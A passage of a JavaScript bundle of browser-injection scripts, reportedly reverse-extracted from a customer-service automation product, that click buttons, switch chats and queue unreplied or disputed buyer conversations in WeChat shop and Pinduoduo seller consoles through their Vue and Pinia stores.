 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 145-window..js (919 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  setTimeout(() => {
    let success = 0;
    // 1. 输入文字
    const ta = document.querySelector('.order-notes-popup-content .weui-desktop-form__textarea');
    if (ta) {
      ta.focus();
      ta.select();
      ta.value = '112233';
      ta.dispatchEvent(new InputEvent('input', { bubbles: true }));
      ta.dispatchEvent(new Event('change', { bubbles: true }));
      // 2. 点击确定
      const confirmBtn = document.querySelector('.order-notes-popup-content .weui-desktop-btn_primary');
      if (confirmBtn) {
        confirmBtn.dispatchEvent(new MouseEvent('mousedown', { bubbles: true, cancelable: true, view: window }));
        confirmBtn.dispatchEvent(new MouseEvent('mouseup', { bubbles: true, cancelable: true, view: window }));
        confirmBtn.click();
        success = 1;
      }
    }
    window.resultFlag = success;
  }, 300);
  return window.resultFlag ?? '0';
})()
    },
    function () {
      // common/147-script.js (origin: 147-script.js, 785 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 147-script.js (785 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function v(e){if(!e)return false;var r=e.getBoundingClientRect();var s=getComputedStyle(e);return r.width>0&&r.height>0&&s.display!='none'&&s.visibility!='hidden';}function c(e){if(!e)return false;e.scrollIntoView({block:'center'});e.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));e.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));e.dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true,view:window}));return true;}var e=Array.from(document.querySelectorAll('#session-transfer')).find(v);if(!e){e=Array.from(document.querySelectorAll('div.func-wrap.bold')).find(function(x){return v(x)&&((x.innerText||x.textContent||'').indexOf('转接')>=0);});}return c(e)?'1':'OPEN_TARGET_MISSING';})()
    },
    function () {
      // common/150-script.js (origin: 150-script.js, 876 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 150-script.js (876 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
const pinia = (() => {
  for (const el of document.querySelectorAll("*")) {
    const app = el.__vueParentComponent?.appContext?.app || el.__vue_app__;
    if (!app) continue;

    if (app.config?.globalProperties?.$pinia?._s) {
      return app.config.globalProperties.$pinia;
    }

    for (const v of Reflect.ownKeys(app._context?.provides || {}).map(k => app._context.provides[k])) {
      if (v?._s instanceof Map) return v;
    }
  }
})();

const roomStore = [...pinia._s.values()]
  .find(s => typeof s.setCurrentRoomFromSearch === "function");

function switchRoom(roomId, lastMsgId = "") {
  const url = new URL(location.href);
  url.searchParams.set("roomId", roomId);
  history.replaceState(history.state, "", url);

  return roomStore.setCurrentRoomFromSearch({
    roomId: String(roomId),
    lastMsgId: String(lastMsgId || "")
  });
}
    },
    function () {
      // common/153-window..js (origin: 153-window..js, 2246 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 153-window..js (2246 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zhikeVideoSessionQueue;if(!q||q.__latestReplyStatePatch)return;q.__latestReplyStatePatch=true;var orig=q.next.bind(q);function T(v){return v===undefined||v===null?'':String(v);}function pinia(){if(window.__zhikeVideoPinia&&window.__zhikeVideoPinia._s)return window.__zhikeVideoPinia;for(var e of document.querySelectorAll('*')){var app=e.__vueParentComponent&&e.__vueParentComponent.appContext&&e.__vueParentComponent.appContext.app||e.__vue_app__;if(!app)continue;if(app.config&&app.config.globalProperties&&app.config.globalProperties.$pinia&&app.config.globalProperties.$pinia._s){window.__zhikeVideoPinia=app.config.globalProperties.$pinia;return window.__zhikeVideoPinia;}var ps=app._context&&app._context.provides||{};for(var k of Reflect.ownKeys(ps)){var v=ps[k];if(v&&v._s instanceof Map){window.__zhikeVideoPinia=v;return v;}}}return null;}function latestActual(roomId){var p=pinia();if(!p)return null;var best=null,bestTime=-1;for(var s of p._s.values()){if(!Array.isArray(s.msgList))continue;for(var m of s.msgList){if(T(m.roomId)!==T(roomId))continue;var d=Number(m.msgDirection!==undefined?m.msgDirection:m.msg_direction);if(!(d===1||d===2))continue;var t=Number(m.createTime||m.updateTime||m.create_time_ms||0);if(!best||t>=bestTime){best=m;bestTime=t;}}}return best;}function sessionItem(roomId){var p=pinia();if(!p)return null;for(var s of p._s.values()){for(var key of ['currentSessions','allSessions']){if(!Array.isArray(s[key]))continue;var x=s[key].find(function(v){return T(v&&(v.roomId||v.room_id))===T(roomId);});if(x)return x;}}return null;}q.next=function(){var r=orig();if(!r||!r.rows)return r;var rows=[];for(var i=0;i<r.rows.length;i++){var row=r.rows[i],m=latestActual(row.roomId),item=sessionItem(row.roomId),d=m?Number(m.msgDirection!==undefined?m.msgDirection:m.msg_direction):0,replied=d===2;if(!m&&item&&item.sendByKf===true)replied=true;row.lastActualDirection=d;row.replied=replied;if(!replied)rows.push(row);}var pick=null;for(var j=0;j<rows.length;j++){if(!rows[j].filtered){pick=rows[j];break;}}return {ok:!!pick,reason:pick?'found':(rows.length?'all_filtered':'no_waiting'),index:pick?pick.sourceIndex:-1,count:rows.length,currentRoomId:r.currentRoomId,row:pick,rows:rows};};})()
    },
    function () {
      // common/154-window..js (origin: 154-window..js, 660 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 154-window..js (660 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zhikeVideoSessionQueue;if(!q||q.__hardSelectablePatch)return;q.__hardSelectablePatch=true;var orig=q.next.bind(q);q.next=function(){var r=orig();if(!r||!Array.isArray(r.rows))return r;var eligible=[],blocked=[];for(var i=0;i<r.rows.length;i++){var row=r.rows[i];if(row&&row.filtered!==true&&row.replied!==true)eligible.push(row);else blocked.push(row);}var row=eligible.length?eligible[0]:null;return {ok:!!row,reason:row?'found':(blocked.length?'all_filtered':'no_waiting'),index:row?row.sourceIndex:-1,count:eligible.length,blockedCount:blocked.length,currentRoomId:r.currentRoomId,row:row,rows:eligible,blockedRows:blocked};};})()
    }],
    pdd: [
    function () {
      // pdd/041-script.js (origin: 041-script.js, 957 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 041-script.js (957 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function visible(e){if(!e)return false;var r=e.getBoundingClientRect();return r.width>0&&r.height>0;}try{var all=Array.prototype.slice.call(document.querySelectorAll('.left-panel .header.panel-tab-header i.status'));var icons=all.filter(function(e){return e.querySelector('.status-box li');});var icon=null;for(var i=0;i<icons.length;i++){if(visible(icons[i])){icon=icons[i];break;}}if(!icon&&icons.length)icon=icons[0];if(!icon)return JSON.stringify({ok:0,status:'unknown',status_code:-1,msg:'没有找到拼多多客服状态图标'});var cs=['online','busy','offline'];var current='unknown';for(var j=0;j<cs.length;j++){if(icon.classList.contains(cs[j])){current=cs[j];break;}}var codes={online:1,busy:0,offline:3};var code=Object.prototype.hasOwnProperty.call(codes,current)?codes[current]:-1;return JSON.stringify({ok:1,status:current,status_code:code,msg:''});}catch(e){return JSON.stringify({ok:0,status:'unknown',status_code:-1,msg:String(e&&e.message||e)});}})()
    },
    function () {
      // pdd/098-window..js (origin: 098-window..js, 1425 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 098-window..js (1425 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(() => {
  function getRootVm() {
    return document.querySelector("#app")?.__vue__
      || [...document.querySelectorAll("*")].map(el => el.__vue__).find(Boolean);
  }

  function findVm(vm, pred, seen = new Set()) {
    if (!vm || seen.has(vm)) return null;
    seen.add(vm);
    if (pred(vm)) return vm;
    for (const child of vm.$children || []) {
      const found = findVm(child, pred, seen);
      if (found) return found;
    }
    return null;
  }

  const root = getRootVm();
  const chatVm = findVm(root, vm => typeof vm.handleSelectChatByUid === "function");
  const store = root?.$store || chatVm?.$store;

  if (!chatVm || !store) {
    throw new Error("没找到聊天组件，等页面加载完成后再执行");
  }

  const chats = store.state.chatList || [];
  const uids = chats
    .map(x => x?.userInfo?.uid)
    .filter(Boolean)
    .map(String);

  window.__pddChatUids = uids.slice(0, 2);

  window.switchPddChat = function (uid, chatTypeId = 1) {
    chatVm.tab = "all";
    return chatVm.handleSelectChatByUid(String(uid), chatTypeId);
  };

  window.switchPddChatByIndex = function (index = 0) {
    const uid = window.__pddChatUids[index];
    if (!uid) throw new Error("这个 index 没有 uid");
    return window.switchPddChat(uid);
  };

  console.log("前两个 UID：", window.__pddChatUids);
  console.log("切换第一个：switchPddChatByIndex(0)");
  console.log("切换第二个：switchPddChatByIndex(1)");
})();
    },
    function () {
      // pdd/099-window..js (origin: 099-window..js, 1047 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 099-window..js (1047 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__reviewStablePatch)return;q.__reviewStablePatch=true;function T(v){return v===undefined||v===null?'':String(v);}function load(){try{var a=JSON.parse(sessionStorage.getItem('zk_pdd_filtered_msg_ids')||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function save(s){try{sessionStorage.setItem('zk_pdd_filtered_msg_ids',JSON.stringify(Array.from(s).slice(-800)));}catch(e){}}function bucket(){return Math.floor(Date.now()/600000);}function stable(uid){return T(uid)+'::review@'+bucket();}var orig=q.next.bind(q);q.next=function(){for(var n=0;n<40;n++){var r=orig();if(!r||!r.row||!r.row.review)return r;var uid=T(r.row.uid),oldKey=T(r.row.key),key=stable(uid),s=load();if(s.has(key)){if(oldKey){s.add(oldKey);save(s);}continue;}r.row.msgId='review@'+bucket();r.row.key=key;r.row.filtered=false;return r;}return {ok:false,reason:'review_all_filtered',index:-1,count:0,currentUid:'',row:null,rows:[]};};q.reviewHandled=function(uid){return load().has(stable(uid));};})()
    },
    function () {
      // pdd/100-window..js (origin: 100-window..js, 1430 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 100-window..js (1430 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__visiblePendingPatch)return;q.__visiblePendingPatch=true;function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function load(){try{var a=JSON.parse(sessionStorage.getItem('zk_pdd_filtered_msg_ids')||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function save(s){try{sessionStorage.setItem('zk_pdd_filtered_msg_ids',JSON.stringify(Array.from(s).slice(-800)));}catch(e){}}function visibleRows(){return Array.prototype.slice.call(document.querySelectorAll('div.chat-item-box.transition')).map(function(e){return N(e.innerText||e.textContent||'');}).filter(Boolean);}function active(t){return /待回复|已等待|已超时|NEW|新消息|预警|纠纷预警|请立即跟进|\d+分\d+秒|\d+分钟|\d+秒|\d+小时/.test(t);}function stale(t){return /昨天|前天|\d{4}\/\d{1,2}\/\d{1,2}|\d{1,2}月\d{1,2}日/.test(t);}function matches(row,texts){var name=T(row.name);if(name){for(var i=0;i<texts.length;i++){if(texts[i].indexOf(name)>=0)return active(texts[i])||!stale(texts[i]);}}return false;}var orig=q.next.bind(q);q.next=function(){var texts=visibleRows();for(var n=0;n<50;n++){var r=orig();if(!r||!r.row)return r;var row=r.row;if(row.review)return r;if(matches(row,texts))return r;var s=load(),key=T(row.key)||T(row.uid)+'::not_visible';s.add(key);save(s);}return {ok:false,reason:'no_visible_pending',index:-1,count:0,currentUid:'',row:null,rows:[]};};})()
    },
    function () {
      // pdd/101-window..js (origin: 101-window..js, 1018 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 101-window..js (1018 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__disputeForceReplyPatch)return;q.__disputeForceReplyPatch=true;function T(v){return v===undefined||v===null?'':String(v);}function markDomArgue(){try{var a=Array.prototype.slice.call(document.querySelectorAll('div.chat-item-box.transition')),warn=[];for(var i=0;i<a.length;i++){var t=T(a[i].innerText||a[i].textContent);if(t.indexOf('纠纷预警')>=0||t.indexOf('请立即跟进')>=0)warn.push(t);}if(!warn.length)return;var e=document.querySelector('#app'),root=e&&e.__vue__,store=root&&root.$store,list=store&&store.state&&Array.isArray(store.state.chatList)?store.state.chatList:[];for(var j=0;j<list.length;j++){var item=list[j]||{},u=item.userInfo||{},name=T(u.nickname||u.nick_name||u.nickName||u.name);if(!name)continue;for(var k=0;k<warn.length;k++){if(warn[k].indexOf(name)>=0){item.isArgue=true;break;}}}}catch(err){}}var orig=q.next.bind(q);q.next=function(){markDomArgue();var r=orig();if(r&&r.row&&r.row.argue){r.row.clickOnly=false;r.reason='found';}return r;};})()
    },
    function () {
      // pdd/102-window..js (origin: 102-window..js, 3730 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 102-window..js (3730 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__reviewClickPatch)return;q.__reviewClickPatch=true;function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function getState(){try{var e=document.querySelector('#app'),r=e&&e.__vue__,s=r&&r.$store;return s&&s.state||{};}catch(err){return {};}}function list(){var s=getState();return Array.isArray(s.chatList)?s.chatList:[];}function load(){try{var a=JSON.parse(sessionStorage.getItem('zk_pdd_filtered_msg_ids')||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function mid(m){if(!m)return '';return T(m.msg_id||m.msgId||m.server_id||m.serverId||m.id||m.ts||m.create_time);}function buyer(m,uid){if(!m)return false;var f=m.from||{};return T(f.role)==='user'||T(f.uid)===uid||Number(m.need_reply)===1;}function latestBuyer(item,uid){var a=item&&Array.isArray(item.messageList)?item.messageList:[],best=null,bestTs=-1;for(var i=0;i<a.length;i++){var m=a[i]||{};if(!buyer(m,uid))continue;var ts=Number(m.ts||m.create_time||0);if(!best||ts>=bestTs){best=m;bestTs=ts;}}var last=item&&item.lastMessage||{};if(buyer(last,uid)&&(!best||Number(last.ts||last.create_time||0)>=bestTs))best=last;return best;}function reviewTexts(){var arr=[],a=Array.prototype.slice.call(document.querySelectorAll('div'));for(var i=0;i<a.length;i++){var t=N(a[i].innerText||a[i].textContent||'');if(t.indexOf('已被自动回复')>=0&&t.indexOf('对话待复核')>=0){var rs=a[i].querySelectorAll('div.chat-item-box.transition');for(var j=0;j<rs.length&&j<100;j++)arr.push(N(rs[j].innerText||rs[j].textContent||''));}}return arr;}function isReview(item,last,name,texts){var u=item&&item.userInfo||{},text=N([item&&item.reviewText,item&&item.groupName,item&&item.group_name,item&&item.categoryName,u&&u.reviewText,last&&last.content,last&&last.summary].join(' '));if(item&&(item.isAutoReply||item.autoReply||item.needReview||item.isReview||item.reviewStatus||item.review))return true;if(text.indexOf('对话待复核')>=0||text.indexOf('待复核')>=0||text.indexOf('已被自动回复')>=0)return true;if(!name)return false;for(var i=0;i<texts.length;i++){if(texts[i].indexOf(name)>=0)return true;}return false;}var orig=q.next.bind(q);q.next=function(){var r=orig();if(!r)return r;var a=list(),texts=reviewTexts(),rows=(r.rows||[]).slice(),seen={};for(var x=0;x<rows.length;x++)seen[rows[x].uid]=rows[x];for(var i=0;i<a.length;i++){var item=a[i]||{},u=item.userInfo||{},last=item.lastMessage||{},uid=T(u.uid),name=N(u.nickname||u.nick_name||u.nickName||u.name);if(!uid||!isReview(item,last,name,texts))continue;var pm=latestBuyer(item,uid),id=mid(pm)||mid(last)||('review:'+(N((pm&&pm.content)||last.content)||i)),key=uid+'::'+id,row=seen[uid];if(row){row.review=true;row.argue=false;row.clickOnly=true;row.msgId=id;row.key=key;row.filtered=load().has(key);}else{var scoreTs=Number(pm&&(pm.ts||pm.create_time)||last.ts||0);row={uid:uid,name:name,msgId:id,unReplyTs:Number(item.unReplyTs||last.last_unreply_time||0),scoreTs:scoreTs,waitSeconds:scoreTs?Math.max(0,Math.floor(Date.now()/1000-scoreTs)):0,key:key,filtered:load().has(key),isCurrent:uid===T(r.currentUid),clickOnly:true,review:true,argue:false,offline:!!last.offline_status,chatTypeId:Number(item.chat_type_id||1),sourceIndex:i,lastText:N((pm&&pm.content)||last.content),lastRole:T(((pm&&pm.from)||last.from||{}).role)};seen[uid]=row;rows.push(row);}}rows.sort(function(x,y){return y.waitSeconds-x.waitSeconds||x.sourceIndex-y.sourceIndex;});var pick=null;for(var j=0;j<rows.length;j++){if(!rows[j].filtered){pick=rows[j];break;}}return {ok:!!pick,reason:pick?'found':(rows.length?'all_filtered':'no_waiting'),index:pick?pick.sourceIndex:-1,count:rows.length,currentUid:r.currentUid,row:pick,rows:rows};};})()
    },
    function () {
      // pdd/103-window..js (origin: 103-window..js, 1170 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 103-window..js (1170 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__preserveTabPatch)return;q.__preserveTabPatch=true;function T(v){return v===undefined||v===null?'':String(v);}function getRoot(){var e=document.querySelector('#app'),r=e&&e.__vue__;if(r)return r;var a=document.querySelectorAll('*');for(var i=0;i<a.length;i++){if(a[i].__vue__)return a[i].__vue__;}return null;}function findVm(vm,seen){if(!vm||seen.has(vm))return null;seen.add(vm);try{if(typeof vm.handleSelectChatByUid==='function')return vm;}catch(e){}var c=vm.$children||[];for(var i=0;i<c.length;i++){var x=findVm(c[i],seen);if(x)return x;}return null;}q.switchChat=function(uid,chatTypeId){try{var root=getRoot();if(!root)return {ok:false,reason:'root_missing'};var chatVm=findVm(root,new Set());if(!chatVm)return {ok:false,reason:'chat_vm_missing'};uid=T(uid);if(!uid)return {ok:false,reason:'uid_missing'};var before=T(chatVm.tab),result=chatVm.handleSelectChatByUid(uid,Number(chatTypeId)||1);return {ok:true,uid:uid,chatTypeId:Number(chatTypeId)||1,tabBefore:before,tabAfter:T(chatVm.tab),result:result===undefined||result===null?'':T(result)};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}};})()
    },
    function () {
      // pdd/104-window..js (origin: 104-window..js, 3386 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 104-window..js (3386 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__disputeReplyPatch)return;q.__disputeReplyPatch=true;function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function getRoot(){var e=document.querySelector('#app'),r=e&&e.__vue__;if(r)return r;var a=document.querySelectorAll('*');for(var i=0;i<a.length;i++){if(a[i].__vue__)return a[i].__vue__;}return null;}function getState(){try{var r=getRoot(),s=r&&r.$store;return s&&s.state||{};}catch(e){return {};}}function list(){var s=getState();return Array.isArray(s.chatList)?s.chatList:[];}function load(){try{var a=JSON.parse(sessionStorage.getItem('zk_pdd_filtered_msg_ids')||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function mid(m){if(!m)return '';return T(m.msg_id||m.msgId||m.server_id||m.serverId||m.id||m.ts||m.create_time);}function buyer(m,uid){if(!m)return false;var f=m.from||{};return T(f.role)==='user'||T(f.uid)===uid||Number(m.need_reply)===1;}function latestBuyer(item,uid){var a=item&&Array.isArray(item.messageList)?item.messageList:[],best=null,bestTs=-1;for(var i=0;i<a.length;i++){var m=a[i]||{};if(!buyer(m,uid))continue;var ts=Number(m.ts||m.create_time||0);if(!best||ts>=bestTs){best=m;bestTs=ts;}}var last=item&&item.lastMessage||{};if(buyer(last,uid)&&(!best||Number(last.ts||last.create_time||0)>=bestTs))best=last;return best;}function argue(item,last){var u=item&&item.userInfo||{},text=N([item&&item.argueText,item&&item.argueInfo,item&&item.remindText,item&&item.tagText,item&&item.flagText,u.argueText,last&&last.content,last&&last.summary].join(' '));return !!(item&&(item.isArgue||item.is_argue||item.argue||item.dispute||Number(item.argueStatus)>0))||!!(last&&(last.isArgue||last.is_argue||last.argue||last.dispute))||text.indexOf('纠纷预警')>=0||text.indexOf('请立即跟进')>=0;}var origNext=q.next.bind(q);q.next=function(){var r=origNext();if(!r)return r;var a=list(),rows=(r.rows||[]).slice(),seen={};for(var x=0;x<rows.length;x++)seen[rows[x].uid]=rows[x];for(var i=0;i<a.length;i++){var item=a[i]||{},u=item.userInfo||{},last=item.lastMessage||{};if(!argue(item,last))continue;var uid=T(u.uid);if(!uid)continue;var pm=latestBuyer(item,uid),hasBuyer=!!pm,id=mid(pm)||mid(last)||('argue:'+i),key=uid+'::'+id,scoreTs=Number(pm&&(pm.ts||pm.create_time)||item.unReplyTs||last.ts||0),row=seen[uid];if(row){row.argue=true;row.clickOnly=!hasBuyer;row.msgId=id;row.key=key;row.filtered=load().has(key);if(pm)row.lastText=N(pm.content);}else{row={uid:uid,name:N(u.nickname||u.nick_name||u.nickName||u.name),msgId:id,unReplyTs:Number(item.unReplyTs||last.last_unreply_time||0),scoreTs:scoreTs,waitSeconds:scoreTs?Math.max(0,Math.floor(Date.now()/1000-scoreTs)):0,key:key,filtered:load().has(key),isCurrent:uid===T(r.currentUid),clickOnly:!hasBuyer,argue:true,offline:!!last.offline_status,chatTypeId:Number(item.chat_type_id||1),sourceIndex:i,lastText:N((pm&&pm.content)||last.content),lastRole:T(((pm&&pm.from)||last.from||{}).role)};seen[uid]=row;rows.push(row);}}rows.sort(function(x,y){return y.waitSeconds-x.waitSeconds||x.sourceIndex-y.sourceIndex;});var pick=null;for(var j=0;j<rows.length;j++){if(!rows[j].filtered){pick=rows[j];break;}}return {ok:!!pick,reason:pick?'found':(rows.length?'all_filtered':'no_waiting'),index:pick?pick.sourceIndex:-1,count:rows.length,currentUid:r.currentUid,row:pick,rows:rows};};})()
    },
    function () {
      // pdd/105-window..js (origin: 105-window..js, 5336 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 105-window..js (5336 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var VER=1,KEY='zk_pdd_filtered_msg_ids';if(window.__zkPddPositionQueue&&window.__zkPddPositionQueue.v===VER)return 'cached';function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function load(){try{var a=JSON.parse(sessionStorage.getItem(KEY)||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function save(s){try{sessionStorage.setItem(KEY,JSON.stringify(Array.from(s).slice(-800)));}catch(e){}}function getRoot(){var e=document.querySelector('#app'),r=e&&e.__vue__;if(r)return r;var a=document.querySelectorAll('*');for(var i=0;i<a.length;i++){if(a[i].__vue__)return a[i].__vue__;}return null;}function findVm(vm,pred,seen){if(!vm||seen.has(vm))return null;seen.add(vm);try{if(pred(vm))return vm;}catch(e){}var c=vm.$children||[];for(var i=0;i<c.length;i++){var x=findVm(c[i],pred,seen);if(x)return x;}return null;}function ctx(){var root=getRoot();if(!root)throw new Error('root_missing');var chatVm=findVm(root,function(vm){return typeof vm.handleSelectChatByUid==='function';},new Set());var store=root.$store||chatVm&&chatVm.$store;if(!store)throw new Error('store_missing');var state=store.state||{};return {root:root,chatVm:chatVm,store:store,state:state,list:Array.isArray(state.chatList)?state.chatList:[],current:state.currentUserInfo||null};}function mid(m){if(!m)return '';return T(m.msg_id||m.msgId||m.server_id||m.serverId||m.id||m.ts||m.create_time);}function buyerMsg(m,uid){if(!m)return false;var f=m.from||{},role=T(f.role),fu=T(f.uid);return role==='user'||fu===uid||Number(m.need_reply)===1;}function pendingMessage(item,uid,pendingTs){var list=Array.isArray(item.messageList)?item.messageList:[],target=Number(pendingTs||0),lastBuyer=null;for(var i=list.length-1;i>=0;i--){var m=list[i]||{},ts=Number(m.ts||m.last_unreply_time||0),isBuyer=buyerMsg(m,uid);if(target&&ts===target&&isBuyer)return m;if(!lastBuyer&&isBuyer)lastBuyer=m;}var last=item.lastMessage||{};if(buyerMsg(last,uid))return last;return lastBuyer||last||{};}function meta(item,index,currentUid){if(!item||!item.userInfo)return null;var uid=T(item.userInfo.uid);if(!uid||item.spam||item.isTempShielding)return null;var last=item.lastMessage||{},pendingTs=Number(item.unReplyTs||last.last_unreply_time||0),clickOnly=!!(item.isArgue||last.isArgue),offline=!!last.offline_status;if(!(pendingTs>0||clickOnly||offline))return null;var pm=pendingMessage(item,uid,pendingTs),msgId=mid(pm)||mid(last),scoreTs=Number(pm.ts||pendingTs||last.ts||0),waitSeconds=scoreTs?Math.max(0,Math.floor(Date.now()/1000-scoreTs)):0,key=uid+'::'+(msgId||('pending:'+scoreTs));return {uid:uid,name:N(item.userInfo.nickname||item.userInfo.nick_name||item.userInfo.nickName||item.userInfo.name),msgId:msgId,unReplyTs:pendingTs,scoreTs:scoreTs,waitSeconds:waitSeconds,key:key,filtered:load().has(key),isCurrent:uid===currentUid,clickOnly:clickOnly,offline:offline,chatTypeId:Number(item.chat_type_id||1),sourceIndex:index,lastText:N(last.content),lastRole:T(last.from&&last.from.role)};}function dump(){try{var c=ctx(),cur=c.current&&c.current.userInfo?T(c.current.userInfo.uid):'',rows=[],seen={};for(var i=0;i<c.list.length;i++){var r=meta(c.list[i],i,cur);if(r&&!seen[r.key]){seen[r.key]=1;rows.push(r);}}rows.sort(function(a,b){return b.waitSeconds-a.waitSeconds||a.sourceIndex-b.sourceIndex;});return {ok:true,currentUid:cur,count:rows.length,rows:rows};}catch(e){return {ok:false,reason:T(e&&e.message||e),count:0,rows:[]};}}function next(){var d=dump();if(!d.ok)return d;var row=null;for(var i=0;i<d.rows.length;i++){if(!d.rows[i].filtered){row=d.rows[i];break;}}return {ok:!!row,reason:row?'found':(d.rows.length?'all_filtered':'no_waiting'),index:row?row.sourceIndex:-1,count:d.rows.length,currentUid:d.currentUid,row:row,rows:d.rows};}function mark(uid,msgId){try{uid=T(uid);var d=dump(),row=null;if(uid){for(var i=0;i<d.rows.length;i++){if(d.rows[i].uid===uid){row=d.rows[i];break;}}}else{uid=d.currentUid;for(var j=0;j<d.rows.length;j++){if(d.rows[j].uid===uid){row=d.rows[j];break;}}}if(!uid)return {ok:false,reason:'uid_missing'};var id=T(msgId||row&&row.msgId||('pending:'+(row&&row.scoreTs||''))),key=uid+'::'+id,s=load();s.add(key);save(s);return {ok:true,uid:uid,msgId:id,key:key};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}}function markCurrent(){try{var c=ctx(),uid=T(c.current&&c.current.userInfo&&c.current.userInfo.uid);return uid?mark(uid,''):{ok:false,reason:'current_uid_missing'};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}}function clear(){save(new Set());return {ok:true};}function currentUid(){try{var c=ctx();return T(c.current&&c.current.userInfo&&c.current.userInfo.uid);}catch(e){return '';}}function switchChat(uid,chatTypeId){try{var c=ctx();if(!c.chatVm||typeof c.chatVm.handleSelectChatByUid!=='function')return {ok:false,reason:'chat_vm_missing'};uid=T(uid);if(!uid)return {ok:false,reason:'uid_missing'};c.chatVm.tab='all';var result=c.chatVm.handleSelectChatByUid(uid,Number(chatTypeId)||1);return {ok:true,uid:uid,chatTypeId:Number(chatTypeId)||1,result:result===undefined||result===null?'':T(result)};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}}window.__zkPddPositionQueue={v:VER,next:next,dump:dump,mark:mark,markCurrent:markCurrent,clear:clear,current:currentUid,switchChat:switchChat};return 'OK';})()
    },
    function () {
      // pdd/106-window..js (origin: 106-window..js, 1931 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 106-window..js (1931 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__latestBuyerMsgPatch)return;q.__latestBuyerMsgPatch=true;var orig=q.next.bind(q);function T(v){return v===undefined||v===null?'':String(v);}function getRoot(){var e=document.querySelector('#app'),r=e&&e.__vue__;if(r)return r;var a=document.querySelectorAll('*');for(var i=0;i<a.length;i++){if(a[i].__vue__)return a[i].__vue__;}return null;}function list(){try{var r=getRoot(),s=r&&r.$store;return s&&s.state&&Array.isArray(s.state.chatList)?s.state.chatList:[];}catch(e){return [];}}function load(){try{var a=JSON.parse(sessionStorage.getItem('zk_pdd_filtered_msg_ids')||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function mid(m){if(!m)return '';return T(m.msg_id||m.msgId||m.server_id||m.serverId||m.id||m.ts||m.create_time);}function buyer(m,uid){if(!m)return false;var f=m.from||{};return T(f.role)==='user'||T(f.uid)===uid||Number(m.need_reply)===1;}function latest(item,uid){var 